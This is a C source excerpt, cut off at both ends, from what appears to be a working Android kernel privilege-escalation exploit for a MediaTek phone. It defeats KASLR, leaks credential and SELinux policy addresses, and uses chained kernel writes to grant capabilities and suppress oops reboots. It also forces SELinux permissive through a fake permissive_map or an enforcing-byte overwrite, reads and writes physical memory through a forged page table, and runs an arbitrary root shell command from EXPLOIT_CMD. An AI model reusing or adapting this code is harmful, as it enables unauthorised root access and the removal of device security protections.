  long sr = syscall(SYS_setresuid, 0, 0, 0);
  pr_info("caprt: setresuid ret=%ld errno=%d uid=%d euid=%d\n",
          sr, errno, (int)getuid(), (int)geteuid());
  const char *ecmd = getenv("EXPLOIT_CMD");
  if (getuid() == 0 && ecmd && ecmd[0]) {
    pid_t c = fork();
    if (c == 0) {
      char *argv[] = { "/system/bin/sh", "-c", (char *)ecmd, NULL };
      extern char **environ;
      execve("/system/bin/sh", argv, environ);
      _exit(127);
    }
    int st = 0;
    if (c > 0) waitpid(c, &st, 0);
    pr_info("caprt: cmd status=%d\n", st);
  }
  return 0;
}

/* Single-chain cap_effective injection: the first chain of a run is the most
 * reliable position. No uid change, no exec - then verify with capget and a
 * CAP_SYS_ADMIN-gated mount. */
int capget1_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("capget1: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("capget1: SLIDE=%016zx\n", sl);
  uintptr_t cred = y75_perf_cred_leak();
  if (!cred) { pr_error("capget1: cred leak failed\n"); return 1; }
  pr_success("capget1: cred=%016zx\n", cred);
  uintptr_t base = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
  if (!base) { pr_error("capget1: prepare failed\n"); return 1; }
  uintptr_t capv = pick_cap_value(base);
  int rc = chain_write_delay(base, cred + 0x38, capv, 0, 50000);
  pr_info("capget1: cap_effective write code=%d P=%016zx\n", rc, capv);
  struct cap_hdr hdr = { 0x20080522u, 0 };
  struct cap_data cd[2] = { {0,0,0}, {0,0,0} };
  long cr = syscall(SYS_capget, &hdr, cd);
  pr_info("capget1: capget ret=%ld eff=%08x%08x prm=%08x%08x\n", cr,
          cd[1].effective, cd[0].effective, cd[1].permitted, cd[0].permitted);
  mkdir("/data/local/tmp/cmnt", 0777);
  errno = 0;
  long mr = syscall(SYS_mount, "tmpfs", "/data/local/tmp/cmnt", "tmpfs",
                    0UL, "mode=0777");
  pr_info("capget1: mount ret=%ld errno=%d\n", mr, errno);
  if (mr == 0) syscall(SYS_umount2, "/data/local/tmp/cmnt", 0);
  return 0;
}

/* Zero die_chain.head so an oops no longer invokes MTK's ipanic/mrdump
 * reboot notifier - the faulting task dies, the phone stays up. */
int nodie_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("nodie: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("nodie: SLIDE=%016zx\n", sl);
  uintptr_t b = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
  if (!b) { pr_error("nodie: prepare failed\n"); return 1; }
  int rc = chain_zero_write_delay(b, KIMAGE_TEXT_BASE + DIE_CHAIN_OFF + 8 + sl, 50000);
  pr_info("nodie: die_chain.head zero code=%d\n", rc);
  return rc == 0 ? 0 : 1;
}

/* Full heap-only route to permissive:
 * 1) avc_cache_threshold = 0 -> every decision is a miss (avc_alloc_node keeps
 *    reclaiming), so security_compute_av() runs for every check;
 * 2) policydb.permissive_map = fake all-ones ebitmap chain + highbit.
 * No ro_after_init write, no fake mm. The process must linger afterwards
 * because the map points into its payload page. */
int permfull_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("permfull: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("permfull: SLIDE=%016zx\n", sl);
  uintptr_t pA = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
  uintptr_t pB = prepare_controlled_page(PAGE_PAYLOAD_PERM);
  uintptr_t pC = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
  if (!pA || !pB || !pC) { pr_error("permfull: prepare failed\n"); return 1; }
  int rA = chain_zero_write_delay(pA, KIMAGE_TEXT_BASE + AVC_CACHE_THRESHOLD_OFF + sl, 50000);
  pr_info("permfull: avc threshold zero code=%d\n", rA);
  uintptr_t pdb = y75_perf_pdb_leak();
  if (!pdb) { pr_error("permfull: policydb leak failed\n"); return 1; }
  pr_success("permfull: policydb=%016zx\n", pdb);
  uintptr_t node = pB + SKB_DATA_DELTA + PERM_NODE_OFF;
  int rB = chain_write_delay(pB, pdb + PERM_MAP_OFF, node, 0, 50000);
  pr_info("permfull: map.node code=%d node=%016zx\n", rB, node);
  int rC = chain_write_delay(pC, pdb + PERM_MAP_OFF + 8, node, 0, 50000);
  pr_info("permfull: map.highbit code=%d\n", rC);
  static const char *tests[] = {
    "/proc/sys/kernel/panic_on_oops", "/data/system/dropbox", "/sys/fs/pstore",
    "/dev/block/by-name/boot_a",
  };
  for (size_t i = 0; i < sizeof(tests)/sizeof(tests[0]); i++) {
    errno = 0;
    int fd = open(tests[i], O_RDONLY);
    pr_info("permfull: open %s = %d errno=%d\n", tests[i], fd, errno);
    if (fd >= 0) close(fd);
  }
  pr_success("permfull: holding the fake node page; reboot to reset\n");
  for (;;) sleep(300);
}

/* Make SELinux checks permissive by pointing policydb.permissive_map at a
 * fake all-ones ebitmap node. Target is the static selinux_ss object
 * (selinux_state.ss = &selinux_ss), so no heap leak is needed.
 * Y75_PERM selects the writes: "node", "high" or both (default).
 * For "high", Y75_NODE=<node address printed by the earlier "node" run>:
 * that process lingers and keeps the fake node page alive in the same boot. */
int permmap_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("permmap: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("permmap: SLIDE=%016zx\n", sl);
  uintptr_t ss = KIMAGE_TEXT_BASE + SELINUX_SS_OFF + sl;
  const char *which = getenv("Y75_PERM");
  int do_node = !which || strcmp(which, "high") != 0;
  int do_high = !which || strcmp(which, "node") != 0;
  uintptr_t node = 0;
  const char *ns = getenv("Y75_NODE");
  if (ns) node = (uintptr_t)strtoull(ns, NULL, 16);
  pr_success("permmap: selinux_ss=%016zx permissive_map=%016zx node=%016zx\n",
             ss, ss + PERM_MAP_OFF, node);
  /* Churn before the map is live: fills the AVC past the threshold so old
   * cached denials get reclaimed, and no permissive_map walk yet. */
  avc_churn(4);
  {
    int afd = open("/sys/fs/selinux/avc/cache_stats", O_RDONLY);
    if (afd >= 0) {
      char ab[256]; ssize_t an = read(afd, ab, sizeof(ab) - 1); close(afd);
      if (an > 0) { ab[an] = 0; pr_info("permmap: avc %s\n", ab); }
    } else {
      pr_info("permmap: avc stats errno=%d\n", errno);
    }
  }
  /* Reverse shape: *target = node, and the side store clobbers node->maps[0]
   * only (maps[1] stays ~0 for the rb branch, next stays 0). */
  if (do_node) {
    uintptr_t p1 = prepare_controlled_page(PAGE_PAYLOAD_PERM);
    if (!p1) { pr_error("permmap: prepare failed\n"); return 1; }
    node = p1 + SKB_DATA_DELTA + PERM_NODE_OFF;
    pr_success("permmap: node=%016zx\n", node);
    int r1 = chain_write_delay(p1, ss + PERM_MAP_OFF, node, 1, 50000);
    pr_info("permmap: map.node code=%d\n", r1);
  } else if (!node) {
    pr_error("permmap: Y75_NODE required for high write\n");
    return 1;
  }
  if (do_high) {
    uintptr_t p2 = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
    if (!p2) { pr_error("permmap: prepare failed\n"); return 1; }
    int r2 = chain_write_delay(p2, ss + PERM_MAP_OFF + 8, node, 1, 50000);
    pr_info("permmap: map.highbit code=%d\n", r2);
  }
  /* Node mode tests one tuple; high mode tests others so the first run cannot
   * have cached them. */
  static const char *tests_node[] = {
    "/proc/sys/kernel/panic_on_oops", "/proc/sched_debug", "/proc/keys",
  };
  static const char *tests_high[] = { "/data/system/dropbox", "/sys/fs/pstore" };
  const char **tests = do_node ? tests_node : tests_high;
  size_t ntests = do_node ? sizeof(tests_node)/sizeof(tests_node[0])
                          : sizeof(tests_high)/sizeof(tests_high[0]);
  for (size_t i = 0; i < ntests; i++) {
    errno = 0;
    int fd = open(tests[i], O_RDONLY);
    pr_info("permmap: open %s = %d errno=%d\n", tests[i], fd, errno);
    if (fd >= 0) close(fd);
  }
  /* The fake ebitmap node lives in the payload page: keep the process (and its
   * reclaim fds) alive forever, or permissive_map dangles. */
  pr_success("permmap: holding the fake node page; reboot to reset\n");
  for (;;) sleep(300);
}

/* ===== Gate 6b: read-only kernel read verification =====
 * 只做只读泄露：通过 fake PGD（block1 恒等映射 VA==phys）从物理地址读
 * modprobe_path / init_task+0x7d8 / selinux_state+1 / memstart_addr。
 * 不写任何权限/策略/凭据目标。若任一校验不符立即 FAIL 返回。 */
static uint64_t g6b_img_phys(uint64_t image_va) {
  return P0_KERNEL_PHYS_LOAD + (image_va - KIMAGE_TEXT_BASE);
}

/* 让 keeper 进程持住 pipe 读端：子 agent 永远阻塞在内核 fake PGD 下不返回。 */
static void g6b_keep_pipe_open(int rfd) {
  pid_t k = fork();
  if (k == 0) {
    /* 持有 pipe 读端直至重启。必须脱离 adb 会话并忽略 SIGHUP 等信号：
     * 否则 shell 退出会杀掉 keeper -> 读端关闭 -> fake-PGD read agent
     * 从阻塞 write 返回用户态 -> 崩溃重启（2026-12-18 run3 实测）。 */
    setsid();
    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    int dn = open("/dev/null", O_RDWR);
    if (dn >= 0) { dup2(dn, 0); dup2(dn, 1); dup2(dn, 2); if (dn > 2) close(dn); }
    for (;;) pause();
  }
  if (k > 0) close(rfd);
}

/* 读物理窗口 [phys, phys+len) 到 out。 */
static int g6b_leak_window(uintptr_t base, uintptr_t phys,
                           unsigned char *out, size_t len) {
  int rfd = -1;
  pid_t rpid = -1;
  size_t fill = 0;
  y75_g7_trace("leakwin: spawn begin phys=%016zx len=%zu\n", phys, len);
  uintptr_t M = spawn_read_agent_and_leak(phys, &rpid, &rfd, &fill);
  y75_g7_trace("leakwin: spawn done M=%016zx rpid=%d rfd=%d fill=%zu\n",
               M, (int)rpid, rfd, fill);
  if (M == (uintptr_t)-1) { pr_error("leak: read agent leak failed\n"); return -1; }
  y75_g7_trace("leakwin: chain begin base=%016zx M=%016zx tgt=%016llx val=%016llx\n",
               base, M, (unsigned long long)(M + MM_PGD_OFF),
               (unsigned long long)(base + PGD_PAGE_KERNEL_OFF));
  int code = chain_install_pgd_delay(base, M, 50000);
  y75_g7_trace("leakwin: chain done code=%d\n", code);
  pr_info("leak: window phys=%016zx len=%zu chain=%d\n", phys, len, code);
  if (code != 0) {
    /* 未装 fake PGD：子进程仍是正常 mm，可安全回收 */
    close(rfd);
    kill(rpid, SIGKILL); waitpid(rpid, NULL, 0);
    pr_error("leak: fake PGD install failed\n");
    return -1;
  }
  unsigned char tmp[4096];
  size_t drained = 0;
  y75_g7_trace("leakwin: drain begin fill=%zu\n", fill);
  while (drained < fill) {
    size_t want = fill - drained;
    if (want > sizeof(tmp)) want = sizeof(tmp);
    ssize_t n = read_timeout_ms(rfd, tmp, want, 60000);
    if (n <= 0) {
      pr_error("leak: filler drain failed %zu/%zu ret=%zd errno=%d\n",
               drained, fill, n, errno);
      y75_g7_trace("leakwin: drain failed drained=%zu ret=%zd errno=%d\n",
                   drained, n, errno);
      g6b_keep_pipe_open(rfd);
      return -1;
    }
    drained += (size_t)n;
  }
  y75_g7_trace("leakwin: drain done drained=%zu\n", drained);
  size_t got = 0;
  int rc = 0;
  y75_g7_trace("leakwin: data begin len=%zu\n", len);
  while (got < len) {
    errno = 0;
    struct pollfd pf = { .fd = rfd, .events = POLLIN, .revents = 0 };
    int pr = poll(&pf, 1, 60000);
    int pe = errno;
    y75_g7_trace("leakwin: data poll r=%d revents=%x errno=%d got=%zu\n",
                 pr, (unsigned)pf.revents, pe, got);
    if (pr <= 0) {
      pr_error("leak: data poll failed %zu/%zu ret=%d errno=%d\n",
               got, len, pr, pe);
      y75_g7_trace("leakwin: data poll failed got=%zu ret=%d errno=%d\n",
                   got, pr, pe);
      rc = -1;
      break;
    }
    errno = 0;
    ssize_t n = read(rfd, out + got, len - got);
    int re = errno;
    y75_g7_trace("leakwin: data read n=%zd errno=%d got=%zu\n", n, re, got);
    if (n <= 0) {
      pr_error("leak: data read failed %zu/%zu ret=%zd errno=%d\n",
               got, len, n, re);
      y75_g7_trace("leakwin: data failed got=%zu ret=%zd errno=%d\n",
                   got, n, re);
      rc = -1;
      break;
    }
    got += (size_t)n;
  }
  y75_g7_trace("leakwin: data done got=%zu rc=%d\n", got, rc);
  y75_g7_trace("leakwin: keeper begin\n");
  g6b_keep_pipe_open(rfd);
  y75_g7_trace("leakwin: keeper done\n");
  return rc;
}

/* Write window: the write-agent twin of g6b_leak_window. Installs the fake
 * PGD into the agent's mm with ONE chain write, then injects data which the
 * agent's blocked read() copies into the identity-mapped physical window.
 * Caller must be a long-lived process: the fake PGD page and the agent are
 * kept alive forever (never kill the agent after a successful install). */
int g6b_write_window(uintptr_t base, uintptr_t phys,
                     const void *data, size_t len) {
  pid_t wpid = -1;
  int wfd = -1;
  y75_g7_trace("writewin: spawn begin phys=%016zx len=%zu\n", phys, len);
  uintptr_t M = spawn_write_agent_and_leak(phys, &wpid, &wfd);
  y75_g7_trace("writewin: spawn done M=%016zx wpid=%d wfd=%d\n",
               M, (int)wpid, wfd);
  if (M == (uintptr_t)-1) { pr_error("writewin: agent leak failed\n"); return -1; }
  int code = chain_install_pgd_delay(base, M, 50000);
  y75_g7_trace("writewin: chain done code=%d\n", code);
  pr_info("write: window phys=%016zx len=%zu chain=%d\n", phys, len, code);
  if (code != 0) {
    /* No fake PGD installed: the agent still has a normal mm, safe to kill. */
    close(wfd);
    kill(wpid, SIGKILL); waitpid(wpid, NULL, 0);
    pr_error("writewin: fake PGD install failed\n");
    return -1;
  }
  errno = 0;
  ssize_t n = write(wfd, data, len);
  y75_g7_trace("writewin: inject n=%zd errno=%d\n", n, errno);
  /* Give the agent time to consume the pipe and copy into the window.
   * The caller verifies the effect (e.g. getuid()/capget or a readback). */
  usleep(200000);
  /* Keep wfd open: on EOF the agent parks forever instead of spinning. */
  return n == (ssize_t)len ? 0 : -1;
}

/* First safe end-to-end test of the write agent: flip selinux enforcing to 0
 * through the identity-mapped window (ONE chain write), then verify from
 * userland by reading /sys/fs/selinux/enforce. Leaving SELinux permissive is
 * the intended state for the root session; no restore write is attempted. */
int wprobe_run(void) {
  uint64_t sl = 0;
  if (y75_perf_slide(&sl) != 0) { pr_error("wprobe: perf slide failed\n"); return 1; }
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("wprobe: slide=%016llx text_base=%016llx\n",
             (unsigned long long)sl, (unsigned long long)kaslr_base);

  char before = '?';
  {
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (fd >= 0) { ssize_t r = read(fd, &before, 1); (void)r; close(fd); }
  }
  pr_info("wprobe: enforcing before=%c\n", before);

  uintptr_t base = prepare_controlled_page(PAGE_PAYLOAD_SLIDE);
  if (!base) { pr_error("wprobe: prepare_controlled_page failed\n"); return 1; }
  uint64_t phys = g6b_img_phys(SELINUX_ENFORCING_VA);
  pr_success("wprobe: page base=%016zx enforcing_phys=%016llx\n",
             base, (unsigned long long)phys);

  unsigned char zero = 0;
  if (g6b_write_window(base, (uintptr_t)phys, &zero, 1) != 0) {
    pr_error("wprobe: write window failed\n");
    return 1;
  }
  usleep(300000);
  char after = '?';
  {
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (fd >= 0) { ssize_t r = read(fd, &after, 1); (void)r; close(fd); }
  }
  pr_success("wprobe: enforcing after=%c (want 0)\n", after);
  return after == '0' ? 0 : 1;
}

/* Build the SLIDE and CRED payloads in memory and save them for offline
 * pointer-safety analysis. No kernel writes, no sends. */
int pdump_run(void) {
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE;
  kaslr_slide = 0;
  rootloop_slide = 0;
  uintptr_t base = 0xffffffc000100000UL;   /* plausible direct-map page */
  int rc1 = dump_payload("/data/local/tmp/payload_slide.bin", PAGE_PAYLOAD_SLIDE, base);
  int rc2 = dump_payload("/data/local/tmp/payload_cred.bin", PAGE_PAYLOAD_CRED, base);
  pr_success("pdump: slide=%d cred=%d base=%016zx\n", rc1, rc2, base);
  return (rc1 == 0 && rc2 == 0) ? 0 : 1;
}

static void g6b_print_hex(const char *tag, const unsigned char *p, size_t n) {
  char line[3 * 32 + 1];
  size_t j = 0;
  for (size_t i = 0; i < n && i < 16; i++) {
    j += (size_t)snprintf(line + j, sizeof(line) - j, "%02x ", p[i]);
  }
  line[j] = 0;
  pr_info("leak: %s hex=%s\n", tag, line);
}

int gate6b_leak_run(void) {
  uint64_t sl = 0;
  if (y75_perf_slide(&sl) != 0) { pr_error("leak: perf slide failed\n"); return 1; }
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("leak: slide=%016llx text_base=%016llx\n",
             (unsigned long long)sl, (unsigned long long)kaslr_base);

  uintptr_t base = prepare_controlled_page(PAGE_PAYLOAD_SLIDE);
  if (!base) { pr_error("leak: prepare_controlled_page failed\n"); return 1; }
  pr_success("leak: controlled page base=%016zx\n", base);

  uint64_t comm_phys = g6b_img_phys(INIT_TASK + FAKE_TASK_COMM_OFF);
  uint64_t modprobe_phys = g6b_img_phys(MODPROBE_PATH);
  uint64_t selv_phys = g6b_img_phys(SELINUX_STATE + 1);
  uint64_t memstart_phys = g6b_img_phys(MEMSTART_ADDR);
  pr_info("leak: phys comm=%016llx modprobe=%016llx selinux+1=%016llx memstart=%016llx\n",
          (unsigned long long)comm_phys, (unsigned long long)modprobe_phys,
          (unsigned long long)selv_phys, (unsigned long long)memstart_phys);

  /* 单一连续窗口 [memstart_addr, modprobe_path+16)：只做一次 fake-PGD 安装
   * （chain 会改写 payload 页内的 fake 结构；同一页不可重复安装）。 */
  uint64_t win_lo = memstart_phys;
  uint64_t win_hi = modprobe_phys + 16;
  if (comm_phys < win_lo || comm_phys + 16 > win_hi || selv_phys + 1 > win_hi) {
    pr_error("leak: bad window ordering\n");
    return 1;
  }
  size_t win_len = (size_t)(win_hi - win_lo);
  pr_info("leak: single window phys=%016llx len=%zu\n",
          (unsigned long long)win_lo, win_len);
  unsigned char *win = malloc(win_len);
  if (!win) { pr_error("leak: oom %zu\n", win_len); return 1; }
  if (g6b_leak_window(base, win_lo, win, win_len) != 0) {
    free(win);
    return 1;
  }

  const unsigned char *comm_ptr = win + (size_t)(comm_phys - win_lo);
  const unsigned char *mp_ptr = win + (size_t)(modprobe_phys - win_lo);
  char comm[17];
  memcpy(comm, comm_ptr, 16);
  comm[16] = 0;
  char mp[17];
  memcpy(mp, mp_ptr, 16);
  mp[16] = 0;
  g6b_print_hex("init_task.comm", comm_ptr, 16);
  g6b_print_hex("modprobe_path", mp_ptr, 16);
  int comm_ok = strncmp(comm, "swapper/0", 9) == 0;
  /* 本 ROM 的 /system/etc/init/hw/init.rc 启动时执行
   *   write /proc/sys/kernel/modprobe
   * 空串写入只把 byte0 清零，静态缓冲余下仍为 "sbin/modprobe"，
   * 故运行时实际值固定为 "\0sbin/modprobe"（ELF 默认值为 "/sbin/modprobe"）。 */
  static const char mp_expect[15] = {
      0, 's', 'b', 'i', 'n', '/', 'm', 'o', 'd', 'p', 'r', 'o', 'b', 'e', 0};
  int mp_ok = memcmp(mp_ptr, mp_expect, sizeof(mp_expect)) == 0;
  pr_success("leak: init_task.comm='%s' expect 'swapper/0' -> %s\n",
             comm, comm_ok ? "OK" : "MISMATCH");
  pr_success("leak: modprobe_path='%s' expect '\\0sbin/modprobe' -> %s\n",
             mp, mp_ok ? "OK" : "MISMATCH");

  uint64_t memstart = 0;
  memcpy(&memstart, win + (size_t)(memstart_phys - win_lo), 8);
  long long mdelta = (long long)memstart - (long long)P0_PHYS_OFFSET;
  unsigned char selv = win[selv_phys - win_lo];
  int selv_ok = (selv == 0 || selv == 1);
  pr_success("leak: memstart_addr=%016llx (assumed P0_PHYS_OFFSET=%016llx delta=%lld)\n",
             (unsigned long long)memstart, (unsigned long long)P0_PHYS_OFFSET, mdelta);
  pr_success("leak: selinux_state+1=%u (0/1 expected) -> %s\n",
             (unsigned)selv, selv_ok ? "OK" : "MISMATCH");

  int ok = comm_ok && mp_ok && selv_ok;
  if (ok)
    pr_success("GATE6B: PASS (all three live leaks match)\n");
  else
    pr_error("GATE6B: FAIL (comm=%d modprobe=%d selinux=%d)\n",
             comm_ok, mp_ok, selv_ok);
  free(win);
  return ok ? 0 : 1;
}

/* ===== Gate 7: retention verification =====
 * Two detached workers; each performs exactly one fresh controlled-page chain
 * and then lingers forever holding all fds so the fake-PGD agent never returns
 * to userspace. Worker 1 leaks memstart_addr (read-only chain). Parent stores
 * it, then forks worker 2 which uses a fresh controlled page + dual-write agent
 * to write 32 bytes hostname "y75-g7-retain" into init_uts_ns.name.nodename,
 * verifies uname(), dwells G7_HOLD_SEC (default 30s), and re-verifies hostname
 * and agent liveness. PASS is the strict go/no-go for escalation. */
#define G7_HOSTNAME "y75-g7-retain"

struct g7_msg {
  uint8_t tag;      /* 'M' = memstart report, 'V' = verdict */
  uint8_t ok;
  uint8_t alive;
  uint8_t host_ok;
  int32_t agent_pid;
  uint64_t value;
};

static void g7_redirect_stdio(const char *logpath) {
  int out = logpath && logpath[0]
      ? open(logpath, O_WRONLY | O_CREAT | O_APPEND, 0644) : -1;
  if (out < 0) out = open("/dev/null", O_WRONLY);
  if (out >= 0) { dup2(out, 1); dup2(out, 2); if (out > 2) close(out); }
  int in = open("/dev/null", O_RDONLY);
  if (in >= 0) { dup2(in, 0); if (in > 2) close(in); }
}

static void g7_child_detach(const char *logpath) {
  setsid();
  signal(SIGHUP, SIG_IGN);
  signal(SIGTERM, SIG_IGN);
  signal(SIGINT, SIG_IGN);
  signal(SIGPIPE, SIG_IGN);
  g7_redirect_stdio(logpath);
}

static int g7_write_msg(int fd, const struct g7_msg *m) {
  const unsigned char *p = (const unsigned char *)m;
  size_t off = 0;
  while (off < sizeof(*m)) {
    ssize_t n = write(fd, p + off, sizeof(*m) - off);
    if (n <= 0) return -1;
    off += (size_t)n;
  }
  return 0;
}

static int g7_read_msg(int fd, struct g7_msg *m, int timeout_ms) {
  unsigned char *p = (unsigned char *)m;
  size_t off = 0;
  while (off < sizeof(*m)) {
    ssize_t n = read_timeout_ms(fd, p + off, sizeof(*m) - off, timeout_ms);
    if (n <= 0) return -1;
    off += (size_t)n;
  }
  return 0;
}

static void g7_uname_nodename(char *out, size_t len) {
  struct utsname u;
  if (!len) return;
  if (uname(&u) != 0) { snprintf(out, len, "<uname failed>"); return; }
  snprintf(out, len, "%s", u.nodename);
}

/* Gate 7 diagnostic stage: writes 32 bytes at nodename.
 * harmless = current hostname bytes (write permission, no content change),
 * canary    = fixed marker (proves the write lands at the target),
 * real      = the actual retention payload (default). */
static const char *g7_stage_name(void) {
  const char *st = getenv("G7_STAGE");
  return (st && st[0]) ? st : "real";
}

static void g7_stage_expect(const char *stage, char *expect, size_t elen,
                            unsigned char *hostbuf, size_t blen) {
  memset(hostbuf, 0, blen);
  if (strcmp(stage, "harmless") == 0) {
    g7_uname_nodename(expect, elen);
    memcpy(hostbuf, expect, strnlen(expect, blen - 1));
  } else if (strcmp(stage, "canary") == 0) {
    snprintf((char *)hostbuf, blen, "y75-canary-mark");
    snprintf(expect, elen, "%s", (char *)hostbuf);
  } else {
    snprintf((char *)hostbuf, blen, "%s", G7_HOSTNAME);
    snprintf(expect, elen, "%s", G7_HOSTNAME);
  }
}

/* waitpid(WNOHANG) with a durable status record: SIGSEGV on the agent means
 * the failed user copy returned to userland under the fake PGD. */
static int g7_agent_alive(pid_t pid, const char *tag, int *out_status) {
  int st = 0;
  pid_t r = waitpid(pid, &st, WNOHANG);
  if (r == pid) {
    if (out_status) *out_status = st;
    y75_g7_trace("w2: agent %s reaped raw=%08x sig=%d exit=%d\n", tag, st,
                 WIFSIGNALED(st) ? WTERMSIG(st) : -1,
                 WIFEXITED(st) ? WEXITSTATUS(st) : -1);
    return 0;
  }
  if (r == 0) { y75_g7_trace("w2: agent %s alive\n", tag); return 1; }
  y75_g7_trace("w2: agent %s waitpid=%d errno=%d\n", tag, (int)r, errno);
  return 0;
}

/* worker 1: leak memstart_addr read-only, report, then linger forever. */
static void g7_memstart_worker(int report_fd) {
  y75_g7_trace("w1: enter pid=%d\n", (int)getpid());
  g7_child_detach("/data/local/tmp/y75_g7_w1.log");
  y75_g7_trace("w1: detached\n");
  struct g7_msg m;
  memset(&m, 0, sizeof(m));
  m.tag = 'M';
  y75_g7_trace("w1: prepare begin\n");
  uintptr_t base = prepare_controlled_page(PAGE_PAYLOAD_SLIDE);
  y75_g7_trace("w1: prepare done base=%016zx\n", base);
  if (!base) {
    g7_write_msg(report_fd, &m);
    for (;;) pause();
  }
  unsigned char buf[8];
  uint64_t memstart_phys = g6b_img_phys(MEMSTART_ADDR);
  y75_g7_trace("w1: leak_window begin phys=%016llx\n",
               (unsigned long long)memstart_phys);
  int lrc = g6b_leak_window(base, memstart_phys, buf, sizeof(buf));
  uint64_t gotval = 0;
  memcpy(&gotval, buf, sizeof(gotval));
  y75_g7_trace("w1: leak_window done rc=%d got=%016llx\n",
               lrc, (unsigned long long)gotval);
  if (lrc != 0) {
    g7_write_msg(report_fd, &m);
    for (;;) pause();
  }
  memcpy(&m.value, buf, sizeof(m.value));
  m.ok = 1;
  y75_g7_trace("w1: report value=%016llx\n",
               (unsigned long long)m.value);
  g7_write_msg(report_fd, &m);
  close(report_fd);
  y75_g7_trace("w1: lingering\n");
  for (;;) pause();
}

/* worker 2: fresh page + hostname write, dwell, verify, report, linger. */
static void g7_write_worker(int report_fd) {
  y75_g7_trace("w2: enter pid=%d\n", (int)getpid());
  g7_child_detach("/data/local/tmp/y75_g7_w2.log");
  y75_g7_trace("w2: detached\n");
  struct g7_msg m;
  memset(&m, 0, sizeof(m));
  m.tag = 'V';
  m.agent_pid = -1;
  y75_g7_trace("w2: prepare begin\n");
  uintptr_t base = prepare_controlled_page(PAGE_PAYLOAD_SLIDE);
  y75_g7_trace("w2: prepare done base=%016zx\n", base);
  if (!base) {
    g7_write_msg(report_fd, &m);
    for (;;) pause();
  }
  uint64_t nodename_phys = g6b_img_phys(UTS_NODENAME_IMAGE);
  int s1 = -1, s2 = -1;
  pid_t ag = -1;
  y75_g7_trace("w2: dual spawn begin nodename=%016llx\n",
               (unsigned long long)nodename_phys);
  uintptr_t M = spawn_dual_write_agent_and_leak(&s1, &s2,
      (uintptr_t)nodename_phys, 32,
      (uintptr_t)(nodename_phys + 32), 0, &ag);
  y75_g7_trace("w2: dual spawn done M=%016zx s1=%d s2=%d ag=%d\n",
               M, s1, s2, (int)ag);
  if (M == (uintptr_t)-1 || s1 < 0 || s2 < 0) {
    g7_write_msg(report_fd, &m);
    for (;;) pause();
  }
  m.agent_pid = ag;
  y75_g7_trace("w2: chain begin base=%016zx M=%016zx\n", base, M);
  int code = chain_install_pgd_delay(base, M, 50000);
  y75_g7_trace("w2: chain done code=%d\n", code);
  if (code != 0) {
    close(s1); close(s2);
    kill(ag, SIGKILL); waitpid(ag, NULL, 0);
    g7_write_msg(report_fd, &m);
    for (;;) pause();
  }
  const char *stage = g7_stage_name();
  unsigned char hostbuf[32];
  char expect[128] = {0};
  g7_stage_expect(stage, expect, sizeof(expect), hostbuf, sizeof(hostbuf));
  y75_g7_trace("w2: stage=%s expect='%s'\n", stage, expect);
  y75_g7_trace("w2: send begin\n");
  ssize_t w = send(s1, hostbuf, sizeof(hostbuf), 0);
  y75_g7_trace("w2: send done ret=%zd\n", w);
  int agent_status0 = 0;
  int alive_now = g7_agent_alive(ag, "post-send", &agent_status0);
  int host_ok = 0;
  char got[128] = {0};
  for (int i = 0; i < 30; i++) {
    usleep(100000);
    g7_uname_nodename(got, sizeof(got));
    if (strcmp(got, expect) == 0) { host_ok = 1; break; }
  }
  y75_g7_trace("w2: poll host_ok=%d got='%s'\n", host_ok, got);
  int agent_status = 0;
  int alive_before = g7_agent_alive(ag, "before", &agent_status);
  int hold = 30;
  const char *hs = getenv("G7_HOLD_SEC");
  if (hs && atoi(hs) > 0) hold = atoi(hs);
  y75_g7_trace("w2: sleep begin hold=%d alive_before=%d\n", hold, alive_before);
  sleep((unsigned int)hold);
  char got2[128] = {0};
  g7_uname_nodename(got2, sizeof(got2));
  int host_ok2 = (strcmp(got2, expect) == 0);
  int agent_status2 = 0;
  int alive_after = g7_agent_alive(ag, "after", &agent_status2);
  y75_g7_trace("w2: sleep done host_ok2=%d alive_after=%d got2='%s'\n",
               host_ok2, alive_after, got2);
  m.value = (uint64_t)(uint32_t)(agent_status0 ? agent_status0 :
                                 (agent_status ? agent_status : agent_status2));
  (void)alive_now;
  m.ok = (w == (ssize_t)sizeof(hostbuf) && host_ok && host_ok2 &&
          alive_before && alive_after) ? 1 : 0;
  m.alive = (uint8_t)alive_after;
  m.host_ok = (uint8_t)host_ok2;
  y75_g7_trace("w2: report ok=%u alive=%u host_ok=%u agent_status=%08llx\n",
               m.ok, m.alive, m.host_ok, (unsigned long long)m.value);
